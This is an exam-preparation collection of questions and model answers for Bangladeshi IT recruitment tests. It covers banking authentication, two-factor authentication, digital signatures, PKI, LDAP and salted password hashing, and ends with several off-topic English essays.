4. **Your bank has an online banking system and this process is performed by sending OTP in mobile or OTP in mail when a customer transfers money from a mobile banking app or online. This is a secured policy. Without this biometric policy, how can you more secure your online banking? Explain your strategy.** *[Combined Bank Assistant Maintenance Engineer/ Assistant Engineer (IT) 24.02.2024 compact it 306 (ET: BIBM)]*

Answer: SMS/email OTP alone is inadequate — SMS is vulnerable to SIM swap/SS7 interception, and email OTP falls with the account. Without biometrics, security can be strengthened as follows.

   (a) Stronger possession factors
   - Authenticator app TOTP (never transmitted, so it can't be intercepted); push-based approval showing transaction details (so the customer approves a specific transfer, not a relayable code); FIDO2/WebAuthn hardware key (verifies the site's domain, so it's phishing-resistant); transaction signing (OTP derived from amount+beneficiary).

   (b) Device and session controls
   - Device binding/registration for new devices, device fingerprinting, short session timeouts, certificate pinning, and root/jailbreak detection.

   (c) Risk-based (adaptive) authentication
   - Score each transaction on amount, beneficiary history, location, device, time, velocity: low risk → proceed, medium → step-up auth, high → block and call. Highest-value addition, since it applies friction only where warranted.

   (d) Transaction-level controls
   - Cooling-off period for new beneficiaries (defeats most account-takeover fraud), per-transaction/daily limits, dual authorisation above a threshold, and instant debit notifications.

   (e) Backend controls
   - ML-based fraud detection, velocity checks, WAF/rate-limiting/bot detection on login, and SIEM logging with 24/7 monitoring.

   (f) Customer-side measures
   - Awareness campaigns (the bank never asks for an OTP — most fraud is vishing, not technical), and self-service controls to disable transfers or lock the card.

   - If only three could be added: risk-based authentication, beneficiary cooling-off, and push-based approval replacing SMS OTP.

5. **How to work two factor authentication?** *[Mongla Port Authority Assistant Programmer 2023 compact it 574 (ET: N/A)]*

Answer: 2FA works by requiring the user to prove identity twice, using two credentials from different categories.

   Step-by-step working
   ```
   TWO-FACTOR AUTHENTICATION (2FA)

   FACTOR 1 - something you KNOW
       User enters username + password
                 |
                 v
          password correct?  --- no ---> ACCESS DENIED
                 | yes
                 v
   FACTOR 2 - something you HAVE (or ARE)
       Server generates a one-time code (OTP), valid ~30-60 seconds,
       and sends it to the registered phone / authenticator app
                 |
       User enters the OTP
                 |
                 v
          OTP correct and not expired?  --- no ---> ACCESS DENIED
                 | yes
                 v
             ACCESS GRANTED

   The three categories of factor
     KNOW  - password, PIN, security question
     HAVE  - phone (SMS OTP), authenticator app (TOTP), hardware key (FIDO2)
     ARE   - fingerprint, face, iris

   2FA must use TWO DIFFERENT categories. A password plus a security question
   is still one factor, because both are things you know.
   ```

   - Step 1 — the user submits the first factor, usually username and password (something they know).
   - Step 2 — the server verifies it. Failure ends the process here.
   - Step 3 — the server issues a second challenge tied to something the user HAS.
   - Step 4 — the code arrives by SMS or push, or is generated locally by an authenticator app.
   - Step 5 — the user enters it within a short validity window, usually 30 to 60 seconds.
   - Step 6 — the server verifies it and grants access.

   How TOTP works internally
   - The server and the app share a secret key, established once at setup by scanning a QR code.
   - Both compute `HMAC(secret, current 30-second time window)` and take six digits from the result.
   - Because both sides derive the same code independently from the shared secret and the clock, no code is ever transmitted — which is exactly why TOTP resists interception, unlike SMS.

   Why it is secure
   - An attacker with only the password cannot pass step 3; an attacker with only the phone cannot pass step 1.

   Weakest form to avoid where possible
   - SMS OTP — vulnerable to SIM swap fraud and SS7 network interception. Authenticator apps and FIDO2 hardware keys are considerably stronger.

6. **(b) How do you define 2 factor authentication? Give example.** *[BPSC (Multiple Ministry) Assistant Programmer (CSE) 19.07.2023 compact it 486 (ET: N/A)]*

Answer: Two-Factor Authentication is a security mechanism that grants access only after the user successfully presents two pieces of evidence from two DIFFERENT categories of authentication factor.

   The three categories
   - Knowledge — something you know: password, PIN.
   - Possession — something you have: phone, token, smart card.
   - Inherence — something you are: fingerprint, face, iris.

   The defining rule
   - The two factors must be from different categories. Password + security question is not 2FA, because both are knowledge and both fall to a single phishing call.

   Examples

   | System | Factor 1 (know) | Factor 2 |
   |---|---|---|
   | ATM withdrawal | PIN | The physical card (have) |
   | Online banking | Password | OTP to registered mobile (have) |
   | Gmail | Password | Authenticator app code (have) |
   | Mobile banking app | App PIN | Fingerprint (are) |
   | Corporate VPN | Domain password | Hardware token (have) |

   Worked example — bKash transfer
   - The customer opens the app and enters their PIN — factor 1, knowledge.
   - The transaction is authorised only from the registered SIM on the registered device — factor 2, possession.
   - Someone who learns the PIN cannot use it from their own phone; someone who steals the phone does not know the PIN.

   Benefit
   - Even if the password database of a service is breached entirely, accounts protected by 2FA remain secure, because the stolen passwords alone are not enough to log in.

7. **(খ) Authentication বলতে কি বুঝায়? Two Factor Authenticating কি? উদাহরণসহ ব্যাখ্যা করুন।** *[BPSC Assistant Programmer (ICT Ministry) 2021 compact it 769 (ET: N/A)]*

Answer:

    (a) Authentication
    - The process of verifying that a user, device or system genuinely is who or what it claims to be, before granting access.
    - It answers the question "Who are you?".

    Related but distinct terms
    - Identification — claiming an identity, such as entering a username.
    - Authentication — proving that claim, such as entering the password.
    - Authorisation — deciding what the authenticated user is permitted to do.
    - Accounting / auditing — recording what they actually did.

    Authentication methods
    - Password and PIN, OTP, biometrics, smart cards, digital certificates, security tokens.

    (b) Two-Factor Authentication
    - Requiring two credentials from two DIFFERENT categories: something you know, something you have, something you are.
    - The categories must differ — a password plus a security question is not 2FA, since both are knowledge factors.

    Example — internet banking
    - Factor 1: the customer enters their password (something they know).
    - Factor 2: the bank sends a 6-digit OTP to the registered mobile, and the customer enters it (something they have).
    - Access is granted only when both succeed.

    Second example — ATM
    - The card is something you have; the PIN is something you know. This is the oldest and most familiar 2FA in daily life.

    Why it matters
    - Passwords are routinely stolen through phishing, reuse and data breaches. 2FA ensures that a stolen password alone is worthless to the attacker.

8. **What do you mean by two factor authentication? Explain with example.** *[BTRC Assistant Director (Technical) 2019 compact it 1147-1148 (ET: N/A)]*

Answer: Two-Factor Authentication means verifying a user's identity using two independent credentials drawn from two DIFFERENT categories of authentication factor, so that compromising one does not grant access.

    The three categories
    - Something you know — password, PIN, passphrase.
    - Something you have — mobile phone, hardware token, smart card, security key.
    - Something you are — fingerprint, face, iris, voice.

    Example 1 — mobile banking transfer
    - The customer opens the app and enters the PIN. *(know)*
    - The bank sends an OTP to the registered mobile number; the customer enters it. *(have)*
    - Only then is the transfer executed.
    - An attacker who phished the PIN cannot complete the transfer without the physical phone.

    Example 2 — ATM withdrawal
    - Insert the card *(have)*, enter the PIN *(know)*. A stolen card without the PIN, or a known PIN without the card, is useless.

    Example 3 — corporate email
    - Password *(know)* plus a code from Microsoft Authenticator *(have)*.

    Why organisations mandate it
    - Passwords fail constantly through phishing, reuse across sites, and large-scale breaches. 2FA means a leaked password database does not translate into account takeover.
    - Both PCI DSS and the Bangladesh Bank ICT Security Guideline require MFA for administrative and remote access.

    Practical caution
    - SMS OTP is the weakest second factor, being vulnerable to SIM swap and SS7 interception. An authenticator app, push approval, or a FIDO2 hardware key provides substantially stronger protection.

### Digital Signatures & Certificates (7)

1. **ডিজিটাল সিগনেচার (Digital Signature) কী? এর কার্যকারিতা ব্যাখ্যা করুন।** *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 compact it 1464 (ET: N/A)]*

Answer: A digital signature is a cryptographic value attached to an electronic document that proves who created it and that it has not been altered since. It is created by hashing the document and encrypting that hash with the signer's private key.

   How it works
   ![Creating and verifying a digital signature: the document is hashed into a digest, the digest is encrypted with the sender's private key to form the signature, and the receiver verifies it by decrypting the signature with the sender's public key and comparing it with a fresh hash of the document](images/digital-signature-gfg.webp)

   *A digital signature gives three things at once: **authentication** (only the holder of the private key could have made it), **integrity** (any change to the document alters the hash) and **non-repudiation** (the sender cannot later deny signing it). (Diagram: GeeksforGeeks, "Digital Signatures and Certificates".)*

   Effectiveness — the three guarantees it provides
   - Authentication — proves the identity of the signer, since only their private key could produce that signature.
   - Integrity — any change to the document produces a completely different hash (the avalanche effect), so tampering is detected immediately.
   - Non-repudiation — the signer cannot deny having signed. This is legally the most valuable property, and it is what a scanned handwritten signature cannot provide.

   Additional benefits
   - Speed — signing and transmission take seconds instead of days by courier.
   - Cost saving — no paper, printing, postage or physical archive.
   - Legal validity — recognised under the ICT Act 2006 in Bangladesh, administered by the Controller of Certifying Authorities.
   - Verifiability by anyone holding the public key, with no need to contact the signer.

   Where it is used
   - SSL/TLS certificates securing every HTTPS site, signed software updates, e-GP and e-tendering, income tax and VAT returns, banking instructions, and blockchain transactions.

   - Important distinction: a digital signature is a cryptographic construct that can be mathematically verified. An "electronic signature" such as a scanned image of a handwritten signature is neither unique nor verifiable, and can simply be copied onto another document.

2. **Difference between Digital signature and Digital certificate.** *[Sonali & Janata Bank Officer (IT) 14.10.2023 compact it 527 (ET: MIST)]*

Answer:

   | Point | Digital Signature | Digital Certificate |
   |---|---|---|
   | What it is | A cryptographic value attached to a document | An electronic document binding a public key to an identity |
   | Purpose | Prove who signed a document and that it is unaltered | Prove that a public key genuinely belongs to a named entity |
   | Created by | The sender, using their own private key | A Certificate Authority (CA) |
   | Contains | An encrypted hash of the document | Owner name, public key, CA name, validity period, serial number, CA's signature |
   | Standard | RSA, DSA, ECDSA | X.509 |
   | Provides | Authentication, integrity, non-repudiation | Trust and identity binding |
   | Validity | Tied to one specific document | Valid for a period, typically 1-3 years |
   | Analogy | A signature on a letter | A passport proving who you are |

   How they work together
   - A digital signature is only meaningful if the verifier trusts the public key used to check it.
   - The digital certificate is what supplies that trust: it is issued by a trusted CA and itself carries the CA's signature, confirming that this public key really belongs to the named person or server.
   - In HTTPS: the server presents its certificate (proving identity), and uses its private key to create signatures during the TLS handshake (proving it actually holds the matching private key).

   - In short: the certificate establishes WHO owns a key; the signature proves that the key's owner produced this particular document.

   Signature against certificate
   ![The digital signature process, hashing a message and encrypting the hash with the signer's private key](images/digital-signature-gfg.webp)

   *A **digital signature** is produced **by the sender** for **one document**, and proves who sent that document and that it is unchanged. A **digital certificate** is issued **by a Certification Authority** to **a person or server**, and binds a public key to a verified identity. The signature is the act; the certificate is the identity document that lets you trust the public key used to check it. (Diagram: GeeksforGeeks, "Digital Signatures".)*

3. **What is digital signature? Where is it used?** *[BPSC (Ministry of Home Affairs) Assistant Engineer 17.05.2022 compact it 635 (ET: N/A)]*

Answer:

    (a) Digital signature
    - A cryptographic value attached to an electronic document, created by hashing the document and encrypting that hash with the signer's private key. It proves who signed the document and that it has not been altered.
    - It provides three guarantees: authentication, integrity and non-repudiation.

    Working
    - Sign: `Signature = Encrypt(Hash(document), private key)`
    - Verify: decrypt the signature with the signer's public key, hash the received document independently, and compare the two.

    (b) Where it is used

    Internet security
    - SSL/TLS certificates — every HTTPS website relies on digitally signed certificates.
    - Code signing — Windows, Android and macOS verify the signature of software before installing, so malware cannot masquerade as a legitimate update.
    - Signed email (S/MIME, PGP).

    Government and legal
    - e-GP electronic tendering in Bangladesh — bids are digitally signed.
    - Income tax and VAT return filing.
    - Digitally signed government circulars and notifications.
    - Legally valid under the ICT Act 2006, with certificates issued by licensed Certifying Authorities under the CCA.

    Banking and finance
    - Payment instructions and fund transfer authorisation.
    - Inter-bank messaging (SWIFT).
    - Digitally signed statements and contracts.

    Other
    - Blockchain — every cryptocurrency transaction is a digital signature.
    - E-passports and national ID chips.
    - Document management systems and digital contracts.

   What signing proves
   ![A digital signature created by hashing the document and encrypting the hash with the signer's private key, and verified with the signer's public key](images/digital-signature-gfg.webp)

   *A digital signature is the electronic equivalent of a handwritten signature, but stronger: it also proves the document has not changed since it was signed. Used for signing software releases, e-tender and e-filing submissions, email (S/MIME, PGP), TLS certificates issued by a CA, legal contracts, and bank transaction authorisation. (Diagram: GeeksforGeeks, "Digital Signatures".)*

4. **What is a digital signature? Describe its role in digital security?** *[BPSC (Ministry of Agriculture) Assistant Programmer 15.02.2022 compact it 679 (ET: N/A)]*

Answer:

    (a) Digital signature
    - A mathematical scheme for verifying the authenticity and integrity of a digital message or document. The signer hashes the content and encrypts the hash with their private key; anyone can verify it with the corresponding public key.

    (b) Role in digital security

    1. Authentication
    - Proves the identity of the sender. Since only the signer holds the private key, a valid signature could only have been produced by them. This prevents impersonation.

    2. Integrity
    - Any modification to the document, however small, produces an entirely different hash. The verification then fails, so tampering is detected with certainty rather than suspicion.

    3. Non-repudiation
    - The signer cannot later deny having signed, because nobody else possesses that private key. This is what makes digital contracts and payment instructions legally enforceable, and it is a property that no physical measure provides as strongly.

    4. Trust in an untrusted medium
    - The internet is an open network where anyone can claim to be anyone. Digital signatures, combined with certificates from a trusted CA, are what allow a browser to be confident it is really talking to the bank.

    5. Software supply chain protection
    - Code signing means an operating system will refuse to install an update whose signature does not verify, blocking a major malware distribution route.

    6. Enabling paperless processes
    - E-tendering, tax filing, digital contracts and e-governance all depend on it. Without non-repudiation, none of these could replace paper.

    - Limitation worth stating: a digital signature proves who holds the private key, not who was physically at the keyboard. Protecting the private key — in an HSM, smart card or secure enclave — is therefore essential to the whole scheme.

   Its role in security
   ![The creation and verification of a digital signature using the sender's private and public keys](images/digital-signature-gfg.webp)

   *Its role is to supply the three properties encryption alone does not: **authentication** (who sent it), **integrity** (that it was not altered), and **non-repudiation** (the sender cannot deny it). Encryption hides the message; the signature vouches for it. (Diagram: GeeksforGeeks, "Digital Signatures".)*

5. **What is Digital signature? Explain shortly.** *[Microcredit Regulatory Authority (MRA) Assistant Maintenance Engineer 2022 compact it 718 (ET: N/A)]*

Answer: A digital signature is an electronic, cryptographic value attached to a document that proves who created it and that it has not been changed since signing.

    How it works
    - The sender computes a hash of the document, then encrypts that hash with their private key. The result is the signature.
    - The receiver decrypts the signature with the sender's public key to recover the hash, hashes the received document independently, and compares the two values.
    - A match confirms both the sender's identity and the document's integrity.

    What it guarantees
    - Authentication — confirms who signed.
    - Integrity — confirms nothing was altered.
    - Non-repudiation — the signer cannot deny signing.

    Algorithms
    - RSA, DSA, ECDSA, combined with a hash function such as SHA-256.

    Uses
    - SSL/TLS certificates, signed software updates, e-tendering, tax returns, banking instructions, and blockchain transactions.

    - It is legally recognised in Bangladesh under the ICT Act 2006, and it is fundamentally different from a scanned image of a handwritten signature, which can simply be copied onto any document.

   The signature in short
   ![Digital signature creation and verification using a private and public key pair](images/digital-signature-gfg.webp)

   *Hash the document → encrypt the hash with your **private key** → attach it. The receiver decrypts it with your **public key** and compares it with a hash they compute themselves; if the two match, the document is genuine and unaltered. (Diagram: GeeksforGeeks, "Digital Signatures".)*

6. **(b) Write down the purpose of Certification Authority (CA) in Digital Signature.** *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 compact it 797 (ET: N/A)]*

Answer: A Certification Authority (CA) is a trusted third party that issues, manages and revokes digital certificates, binding a public key to a verified identity.

    Purposes of the CA

    1. Identity verification
    - Before issuing a certificate, the CA verifies that the applicant genuinely is the person or organisation they claim to be. This is the foundation of the whole trust model.

    2. Binding a public key to an identity
    - The core problem in public key cryptography is knowing that a public key really belongs to the claimed owner. Without a CA, an attacker could publish their own key labelled "Bangladesh Bank". The certificate, signed by the CA, is the proof of that binding.

    3. Issuing digital certificates
    - The CA issues an X.509 certificate containing the owner's name, public key, validity period, serial number and the CA's own digital signature.

    4. Signing certificates with its own private key
    - The CA's signature is what makes the certificate trustworthy. Verifiers already trust the CA's root certificate, which is pre-installed in browsers and operating systems.

    5. Maintaining a Certificate Revocation List (CRL) / OCSP
    - If a private key is compromised or an employee leaves, the certificate must be invalidated before its expiry date. The CA publishes revocation information so verifiers can check current status.

    6. Establishing the chain of trust
    - Root CA → Intermediate CA → End-entity certificate. A verifier follows this chain up to a root it already trusts.

    7. Key lifecycle management
    - Renewal, re-issuance and archival of certificates.

    In Bangladesh
    - Licensed Certifying Authorities operate under the Controller of Certifying Authorities (CCA), established under the ICT Act 2006. Their certificates give digital signatures legal standing.

    - Without a CA, digital signatures would still prove that the SAME key signed two documents, but not WHOSE key it is — which is precisely what makes a man-in-the-middle attack on unauthenticated key exchange possible.

   Why a CA is needed
   ![A digital signature verified using the sender's public key, which a certificate authority vouches for](images/digital-signature-gfg.webp)

   *Without a CA, nothing stops an attacker publishing a public key under someone else's name. The **Certification Authority** verifies the identity before issuing the certificate, signs that certificate with its own key, publishes revocation information (CRL/OCSP), and acts as the trusted third party both sides already rely on. The whole chain of trust in PKI ends at a root CA your system already trusts. (Diagram: GeeksforGeeks, "Digital Signatures".)*

7. **What is Public Key Infrastructure (PKI)? Explain Digital Signature and Digital Certificate, and describe the working process of a Certificate Authority (CA).** *[Combined Bank Assistant Engineer (IT) 28.11.2026 (ET: CTI)]*

   Answer: `Public Key Infrastructure (PKI)` is the complete framework of hardware, software, policies, and trusted authorities used to create, manage, distribute, and revoke digital certificates. It solves a core problem in public-key cryptography: **how do you trust that a public key really belongs to the person or bank it claims?**

   ![Flow diagram of a digital signature where a message is hashed and signed with a private key, then verified with a public key](images/digital-signature-gfg.webp)

   *How a digital signature proves authenticity and integrity. (Diagram: GeeksforGeeks, "Digital Signatures".)*

   Digital Signature vs Digital Certificate
   - **Digital Signature:** A cryptographic stamp attached to a message or file. The sender creates a `hash` (fixed-length fingerprint) of the data and encrypts that hash with their **private key**. The receiver decrypts it with the sender's **public key** and compares hashes. This proves **authenticity**, **integrity** (not altered), and **non-repudiation** (sender cannot deny sending it).
   - **Digital Certificate:** An electronic ID card (usually `X.509` format) that binds an organization's identity (like `www.bank.com`) to its **public key**. It contains the domain/owner name, public key, validity dates, issuer name, and the CA's digital signature.

   Working Process of a Certificate Authority (CA)
   A `Certificate Authority (CA)` (such as DigiCert or Let's Encrypt) is a trusted third party that issues certificates:
   - **1. Key & CSR Creation:** The bank server generates a public/private key pair and sends a `Certificate Signing Request (CSR)` with its public key and identity details to the CA.
   - **2. Identity Verification:** The CA (often via a Registration Authority) verifies that the applicant truly owns the domain or organization.
   - **3. Certificate Issuance:** The CA packages the identity and public key into an `X.509 Digital Certificate` and signs it with the **CA's private key**.
   - **4. Browser Verification:** When a customer visits the bank's website, the browser checks the certificate's signature using the CA's pre-installed public key and trusts the connection (and checks `CRL`/`OCSP` to ensure it is not revoked).

### Other (LDAP, Password Protection) (2)

1. **Write down the full form of LDAP?** *[BARI Assistant Maintenance Engineer 15.11.2025 compact it 1451 (ET: N/A)]*


Answer: **LDAP — Lightweight Directory Access Protocol.**

   What it is
   - An **application-layer protocol** for reading and maintaining a **distributed directory service** over a TCP/IP network — in practice, the organisation's central list of users, groups, computers and their attributes.
   - "Lightweight" distinguishes it from the older, very heavy **X.500 DAP** standard that it simplified.
   - Default ports: **389** for LDAP, **636** for **LDAPS** (LDAP over SSL/TLS). Plain 389 can also be upgraded to encrypted with **StartTLS**.

   How the data is organised
   - Entries are stored in a **hierarchical tree** called the **Directory Information Tree (DIT)**, read from the leaf upward.

| Abbreviation | Meaning | Example |
|---|---|---|
| `dc` | domain component | `dc=bank,dc=com` |
| `ou` | organisational unit | `ou=IT` |
| `cn` | common name | `cn=Rahim` |
| `uid` | user id | `uid=rahim` |
| `dn` | distinguished name — the full unique path | `cn=Rahim,ou=IT,dc=bank,dc=com` |

   ```
                    dc=com
                       |
                    dc=bank
              /        |        \
          ou=IT    ou=Finance   ou=HR
            |
        cn=Rahim   <- one entry, with attributes:
                      mail, telephoneNumber, memberOf, userPassword
   ```

   Main operations
   - `bind` (authenticate), `search`, `compare`, `add`, `modify`, `delete`, `unbind`.

   What it is used for
   - **Centralised authentication** — one username and password works for email, file shares, the VPN, the intranet and business applications. This is the basis of **single sign-on**.
   - **User and group management** — one place to create a joiner, change a role, or disable a leaver across every system at once.
   - **Authorisation** — group membership (`memberOf`) decides who may access what.
   - **Address book** — email clients look up colleagues' addresses and phone numbers.

   Implementations
   - **Microsoft Active Directory** — by far the most widely deployed; it speaks LDAP and adds Kerberos and group policy.
   - **OpenLDAP** (open source), **Apache Directory Server**, **389 Directory Server**, **Novell eDirectory**.

   Points to note
   - A directory is **read-optimised**: LDAP is designed for very many reads and few writes, which is why it is not a general-purpose database.
   - Always use **LDAPS or StartTLS**. A plain `bind` on port 389 sends the password in clear text across the network.

2. **১৮. পাসওয়ার্ড সুরক্ষা জন্য যে পদ্ধতি ব্যবহার করা হয় তার নাম কী?** *[BPSC Ministry of Women and Children Affairs Assistant Programmer (CSE) 2021 compact it 942 (ET: N/A)]*

Answer: The method used to protect passwords is hashing with a salt — commonly called salted hashing.

    How it works
    - The password is never stored. Instead, a random value called a salt is generated for each user and appended to the password, and the combination is passed through a one-way hash function.
    - Only the salt and the resulting hash are stored.
    - At login, the entered password is combined with the stored salt, hashed the same way, and the two hashes are compared.

    ```
    Stored = salt + Hash(password + salt)
    ```

    Why hashing rather than encryption
    - Hashing is one-way. Even if the entire database is stolen, the original passwords cannot be recovered. Encryption is reversible, so a stolen key would expose every password.

    Why the salt is essential
    - Without a salt, two users with the same password produce the same hash, and pre-computed rainbow tables can reverse common passwords instantly.
    - A unique random salt per user makes every hash different and renders rainbow tables useless.

    Recommended algorithms
    - bcrypt, Argon2 and PBKDF2 — deliberately SLOW, which limits an attacker to a few thousand guesses per second instead of billions.
    - MD5 and SHA-1 must not be used for passwords: they are fast by design, which is exactly the wrong property here.

    Supporting measures
    - Strong password policy, account lockout after failed attempts, multi-factor authentication, and never transmitting passwords except over TLS.

## Cryptography & Network Security (14)


### GK / English Essay Questions (Off-topic) (6)

1. **Focus Witting: Banking Security (English) [Discuss the key security measures used in modern banking applications to protect customer data and prevent fraud.]** *[Senior Officer (IT) Date: 17 October 2015 Full Marks: 200 Time: 2 hours [bitbox it book 229]]*


Answer: (This is an English focus-writing question that appears inside the network-security paper.)

    **Security Measures in Modern Banking Applications**

    Banking applications hold the two things attackers want most — money and identity data — so they are under continuous attack. Modern banks therefore defend in **layers**: if one control fails, another still stands. The main measures are set out below.

    1. Protecting the data itself
    - **Encryption in transit.** Every connection between the app and the bank uses **TLS 1.2 or 1.3**, with **certificate pinning** in the mobile app so that a fake certificate is rejected. This defeats sniffing and man-in-the-middle attacks on public Wi-Fi.
    - **Encryption at rest.** Account records, PINs and personal data are stored encrypted with **AES-256**, so a stolen disk or backup tape is useless. Card data is **tokenised**, meaning the real card number is never stored by the application at all.
    - **Hashed PINs and passwords.** Stored with a slow algorithm such as **bcrypt** or **Argon2**, with a salt, so a database leak does not reveal them.

    2. Proving who the user is
    - **Multi-factor authentication (MFA).** A password (something you know) plus a time-based OTP, a push approval or a biometric (something you have or are). A stolen password alone then becomes useless.
    - **Biometric login** — fingerprint or face — on the device, with the biometric never leaving the phone.
    - **Device binding**, so the account works only from a registered handset, and a transaction from a new device needs re-verification.
    - **Session management**: short idle timeouts, automatic logout, and a session that is invalidated on the server, not just on the screen.

    3. Stopping fraud as it happens
    - **Real-time fraud detection.** Machine-learning models score every transaction against the customer's normal pattern — the amount, the hour, the location, the speed of successive transactions — and hold or block anything anomalous.
    - **Velocity and limit checks**: daily transfer caps, cooling-off periods for a newly added beneficiary, and step-up authentication for a large or unusual payment.
    - **Geolocation and impossible-travel checks**: a login from Dhaka and another from abroad ten minutes later is blocked automatically.

    4. Protecting the application and the network
    - A **Web Application Firewall (WAF)** in front of the service blocks SQL injection, cross-site scripting and credential stuffing.
    - **Secure, signed APIs** with an API gateway, rate limiting and strict input validation.
    - **Network segmentation** and a **DMZ**, so the public-facing servers are never on the same network as the core banking system.
    - **Anti-automation**: CAPTCHA, device fingerprinting and bot detection on login and transfer endpoints.

    5. Controlling the people inside
    - **Role-based access control (RBAC)** and the **principle of least privilege** — an employee sees only what their job requires.
    - **Separation of duties** and **maker–checker approval**, so no single person can both create and approve a payment.
    - **Immutable audit logs** of every access to customer data, reviewed regularly.

    6. Proving it all works
    - **Vulnerability assessment and penetration testing (VAPT)** on a regular cycle, plus **red-team exercises**.
    - Compliance with **PCI-DSS** for card data and with the **Bangladesh Bank ICT Security Guideline**.
    - **Patch management**, **secure coding** reviews, and an **incident-response plan** that is rehearsed, not merely written.
    - **Customer awareness** campaigns, because phishing and OTP-sharing fraud succeed through the customer, not the system.

    **Conclusion.** No single control is enough. Security in banking comes from **defence in depth** — strong cryptography, multi-factor authentication, intelligent fraud monitoring, hardened applications, disciplined internal access control, and an informed customer — tested continuously and improved as the threats change.

2. **Write a paragraph on "Tourism Development in Bangladesh". (07)** *[বাংলাদেশ পল্লী বিদ্যুতায়ন বোর্ড (BREB) তারিখ: ২১/১২/২০২৫ পূর্ণমান: ১০০ সময়: ২.০০ ঘণ্টা পদের নাম: সহকারী প্রোগ্রামার [bitbox it book 316]]*


Answer: (This is an English paragraph question that appears inside the network-security paper.)

    **Tourism Development in Bangladesh**

    Bangladesh holds immense potential for tourism, yet the sector still contributes only a small share of national income. The country's natural and cultural assets are exceptional. **Cox's Bazar** offers the world's longest unbroken natural sea beach, some 120 kilometres of it. The **Sundarbans**, the largest mangrove forest on earth and a UNESCO World Heritage Site, is the only home of the Royal Bengal Tiger. The hill districts of **Bandarban, Rangamati and Khagrachhari**, along with **Sajek Valley**, offer forested hills and lakes, while **Saint Martin's**, the country's only coral island, draws visitors from across the region. The archaeological sites at **Paharpur** (Somapura Mahavihara) and the ruined mosque city of **Bagerhat** are also World Heritage Sites, and **Mahasthangarh** preserves the country's oldest urban remains.

    Realising this potential requires deliberate development. **Connectivity** must improve: better roads, rail links and regional air services to the tourist districts. **Accommodation** needs modern, eco-friendly hotels and resorts at a range of prices, and the sites themselves need clean toilets, safe drinking water and proper waste management. **Digital facilities** — online booking, digital payment and reliable information in English — make the country accessible to foreign visitors, as does a simplified and faster visa process. **Safety and security** for visitors, especially women travellers, must be visible and dependable.

    Equally important is **sustainability**. Uncontrolled construction at Cox's Bazar and pressure on the Sundarbans show how quickly tourism can destroy the very asset it sells. **Community-based eco-tourism**, in which local people own and run the services and keep the income, protects both the environment and the livelihood. With **trained guides**, professional hospitality education and an active international marketing campaign, tourism can become a significant source of foreign exchange and, above all, of employment for young people in regions that have few other industries.

3. **Role of computer on education system in Bangladesh.** *[Bankers' Selection Committee Secretariat Post: Assistant Programmer; Date: 15 Feb, 2024 Exam Taker: ANZA; Post: 35 [bitbox it book 357]]*


Answer: (This is an English essay question that appears inside the network-security paper.)

    **The Role of Computers in the Education System of Bangladesh**

    Computers and information technology have changed how Bangladesh teaches, learns and administers education. The change is visible at every level, from a village primary school to a university research laboratory.

    1. In the classroom
    - **Multimedia classrooms** with projectors and smart boards make abstract ideas in science and mathematics visible. A diagram that takes ten minutes to draw on a blackboard can be shown, animated and discussed in one.
    - **Interactive e-books and digital content.** The **National Curriculum and Textbook Board (NCTB)** publishes every school textbook online, so a student who has lost a book, or lives where delivery is late, is never left without one.
    - **Teacher training and sharing.** Platforms such as **Shikkhok Batayon** let teachers share lesson plans and digital content nationally, and **Muktopaath** offers free online professional courses.

    2. Reaching students who could not be reached
    - **Distance learning and MOOCs** take university-level courses to remote rural areas, to working students and to women who cannot travel.
    - **Bangladesh Open University** and online platforms make a second chance at education possible for adults.
    - During the COVID-19 closures, online classes — however uneven — were the only thing that kept the system running at all, and that experience permanently changed expectations.

    3. In administration
    - **Online admission, registration and result processing**, e-admit cards and digital transcripts have removed enormous amounts of paperwork and queueing.
    - **Automated examination systems** publish results faster and more transparently.
    - **EMIS** — education management information systems — give the ministry real data on enrolment, attendance and dropout, which makes planning possible.

    4. In skills and research
    - **Computer laboratories** and **Sheikh Russel Digital Labs** in schools give students their first contact with programming.
    - At tertiary level, computers enable **research, simulation and data analysis**, and access to international journals and open courseware.
    - **Freelancing and ICT skill training** have turned computer literacy into direct employment for a large number of young Bangladeshis.

    5. The obstacles that remain
    - The **digital divide** between urban and rural areas, and between income groups, is still wide.
    - Unreliable electricity and slow internet in remote areas limit what is possible.
    - Many teachers still lack training and confidence with the technology, and the number of working devices per student is low.
    - **Online safety** — cyberbullying, harmful content and screen addiction — needs attention as access grows.

    **Conclusion.** Computers have made education in Bangladesh wider in reach, faster in administration and richer in content. The remaining task is not to buy more machines but to close the access gap, train the teachers, and make sure the technology serves learning rather than replacing it.

4. **English: “50 years of bangladesh achievement and progress”** *[National Skills Development Authority – NSDA Post: Programmer; Date: 10 March, 2024 Exam Taker: NSDA; Total:90 GK:60, T:30 [bitbox it book 376]]*


Answer: (This is an English essay question that appears inside the network-security paper.)

    **Fifty Years of Bangladesh: Achievement and Progress**

    Bangladesh became independent in **1971**, in a country devastated by war, flood and famine, with little industry and a population most observers expected it could not feed. Fifty years later the picture is very different, and the change is best seen area by area.

    **Economy.** Bangladesh moved from one of the poorest countries in the world to a **lower-middle-income** economy, with sustained growth of around 6–7 percent for most of the 2010s. It met the United Nations criteria for **graduation from Least Developed Country status**. Two pillars carried this: the **ready-made garment industry**, which made Bangladesh the world's second-largest apparel exporter and employs about four million workers, most of them women, and **remittances** from migrant workers abroad.

    **Food and agriculture.** Rice production roughly tripled, and the country reached **food self-sufficiency in rice** — the single achievement that most confounded the predictions of 1971. Bangladesh is also among the world's leading producers of inland fish and vegetables.

    **Human development.** This is where progress has been most striking. **Life expectancy** rose from around 47 years to over 72. **Infant and maternal mortality** fell dramatically. **Primary school enrolment** is now near universal, with **gender parity** in primary and secondary education — an outcome many richer countries have not achieved. Immunisation coverage, oral rehydration therapy and family planning became international models, and **microcredit**, pioneered here, spread worldwide.

    **Infrastructure.** The last decade produced visible mega-projects: the **Padma Multipurpose Bridge** (opened 2022, built largely with domestic finance), the **Dhaka Metro Rail**, the **Bangabandhu Tunnel** under the Karnaphuli, the **Rooppur Nuclear Power Plant**, and a national electricity grid that now reaches almost the whole population.

    **Technology.** Mobile phone and internet penetration grew from almost nothing to the majority of the population. **Mobile financial services** such as bKash and Nagad brought banking to tens of millions who had never had an account. Submarine cable connections, a national payment switch and the growth of the software and freelancing industries built the foundation of a digital economy.

    **The challenges that remain.** Income inequality, urban congestion and air pollution in Dhaka, climate vulnerability and sea-level rise, youth unemployment, governance and corruption, and the need to diversify exports beyond garments before LDC graduation removes trade preferences.

